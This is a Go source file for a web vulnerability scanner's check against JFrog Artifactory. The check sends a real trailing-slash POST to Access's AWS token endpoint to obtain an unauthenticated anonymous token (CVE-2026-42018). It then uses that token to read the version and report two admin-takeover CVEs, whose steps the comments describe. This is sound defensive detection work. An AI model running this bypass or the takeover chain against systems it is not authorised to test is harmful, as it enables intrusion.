package apps

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Artifactory{}) }

const (
	ruleArtifactoryAnonToken = "app.artifactory.cve-2026-42018" //nolint:gosec // a rule ID, not a credential
	ruleArtifactoryScope     = "app.artifactory.cve-2026-42016"
	ruleArtifactoryJoin      = "app.artifactory.cve-2026-82329"
)

// artifactoryFixes lists, for each version-gated CVE, the release that
// fixed it on each line (ascending); see teamcityAffected.
var artifactoryFixes = []struct {
	rule, shown string
	fixed       []string
}{
	{ruleArtifactoryScope, "Access checks a token's signature and issuer but not its scope: the anonymous token this " +
		"server just issued mints one with an administrator's authority (not tried: that creates the token)",
		[]string{"7.133.11"}},
	{ruleArtifactoryJoin, "Access's registry join hands out an administrator's token without authentication (not tried: " +
		"joining registers a service and creates the token)",
		[]string{"7.111.21", "7.117.28", "7.125.20", "7.133.29", "7.146.38", "7.161.20"}},
}

// Artifactory checks self-hosted JFrog Artifactory for a chain exploited
// in the wild (CISA KEV) to take it over.
//
// CVE-2026-42018 (7.111 to 7.146, before each line's fix): Access's AWS
// token exchange, /access/api/v1/aws/token, refuses an unauthenticated
// POST, but the same path with a trailing slash skips authentication and
// issues a token for the internal anonymous user, even with anonymous
// access off. The check posts both (asking for a 60-second token): the
// refusal, then a token whose subject is users/anonymous, is the finding
// (certain). The token is shown cut short.
//
// With that token it reads the version (/artifactory/api/system/version,
// read-only), and reports from it CVE-2026-42016 (before 7.133.11: Access
// doesn't check a token's scope, so the anonymous token mints an
// administrator's) and CVE-2026-82329 (the registry join hands out an
// administrator's token, before 7.111.21, 7.117.28, 7.125.20, 7.133.29,
// 7.146.38 and 7.161.20), both firm: their proofs create tokens.
//
// It runs on Artifactory (its Access service answers /access/api/v1/system/ping).
// Validated on 7.133.10, 7.133.27 and 7.133.29 (OSS) in test/labs/artifactory.
type Artifactory struct{}

func (Artifactory) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.artifactory",
		Name: "JFrog Artifactory anonymous token and takeover chain (CVE-2026-42018, CVE-2026-42016, CVE-2026-82329)",
		Description: "On Artifactory, posts Access's AWS token exchange with and without a trailing slash: a token for " +
			"the anonymous user from the slash, where the bare path is refused, is CVE-2026-42018. With that token, reads " +
			"the version, and reports CVE-2026-42016 and CVE-2026-82329 from it.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "artifactory", "java", "auth"},
		Rules:         []string{ruleArtifactoryAnonToken, ruleArtifactoryScope, ruleArtifactoryJoin},
	}
}

func (Artifactory) Run(ctx context.Context, env *engine.Env) error {
	ping, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/access/api/v1/system/ping"}).String())
	if err != nil || ping.Response.StatusCode != http.StatusOK || strings.TrimSpace(string(ping.Body)) != "OK" {
		return nil
	}
	post := func(path string) (*httpx.Exchange, bool) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, env.Target.ResolveReference(&url.URL{Path: path}).String(),
			strings.NewReader(`{"expires_in":60}`))
		if err != nil {
			return nil, false
		}
		req.Header.Set("Content-Type", "application/json")
		ex, err := env.HTTP.Do(req)
		return ex, err == nil
	}
	bare, ok := post("/access/api/v1/aws/token")
	if !ok || bare.Response.StatusCode != http.StatusUnauthorized {
		return nil
	}
	ex, ok := post("/access/api/v1/aws/token/")
	if !ok || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	var tok struct {
		AccessToken string `json:"access_token"`
	}
	if json.Unmarshal(ex.Body, &tok) != nil || !strings.HasSuffix(artifactorySubject(tok.AccessToken), "/users/anonymous") {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = `POST /access/api/v1/aws/token/ {"expires_in":60}`
	ev.Highlight = "access_token"
	ev.Response.Body = strings.ReplaceAll(ev.Response.Body, tok.AccessToken, artifactoryCut(tok.AccessToken))
	ev.Related = append(ev.Related, bare.Exchange("Without the trailing slash, refused"))
	ev.Data = map[string]string{"shown": "the AWS token exchange, refused without credentials (" + bare.Response.Status +
		"), issued a token for the internal anonymous user (" + artifactorySubject(tok.AccessToken) + ") when the path " +
		"ended in a slash", "token": artifactoryCut(tok.AccessToken) + " (asked to expire in 60 seconds)"}
	loc := finding.Location{URL: ex.Request.URL.String(), Method: http.MethodPost}
	env.Emit(finding.Finding{RuleID: ruleArtifactoryAnonToken, Confidence: finding.ConfidenceCertain, Location: loc, Evidence: ev})

	// The version, read with the anonymous token.
	req, err := http.NewRequestWithContext(ctx, http.MethodGet,
		env.Target.ResolveReference(&url.URL{Path: "/artifactory/api/system/version"}).String(), nil)
	if err != nil {
		return nil
	}
	req.Header.Set("Authorization", "Bearer "+tok.AccessToken)
	vex, err := env.HTTP.Do(req)
	if err != nil || vex.Response.StatusCode != http.StatusOK {
		return nil
	}
	var info struct {
		Version string `json:"version"`
	}
	if json.Unmarshal(vex.Body, &info) != nil {
		return nil
	}
	v, ok := versions.ParseVersion(info.Version)
	if !ok {
		return nil
	}
	for _, c := range artifactoryFixes {
		fixed := teamcityAffected(v, c.fixed)
		if fixed == "" {
			continue
		}
		vev := vex.Evidence()
		vev.Request.Headers["Authorization"] = []string{"Bearer " + artifactoryCut(tok.AccessToken)}
		vev.Highlight = `"version"`
		vev.Data = map[string]string{"version": info.Version, "fixed": fixed, "shown": "Artifactory " + info.Version +
			" (read with the anonymous token CVE-2026-42018 issued): " + c.shown}
		env.Emit(finding.Finding{RuleID: c.rule, Confidence: finding.ConfidenceFirm,
			Location: finding.Location{URL: vex.Request.URL.String(), Method: http.MethodGet}, Evidence: vev})
	}
	return nil
}

// artifactorySubject is a JWT's sub claim, unverified.
func artifactorySubject(jwt string) string {
	parts := strings.Split(jwt, ".")
	if len(parts) != 3 {
		return ""
	}
	b, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return ""
	}
	var claims struct {
		Sub string `json:"sub"`
	}
	if json.Unmarshal(b, &claims) != nil {
		return ""
	}
	return claims.Sub
}

// artifactoryCut shortens a token for evidence.
func artifactoryCut(tok string) string {
	if len(tok) <= 16 {
		return "…"
	}
	return tok[:16] + "…"
}
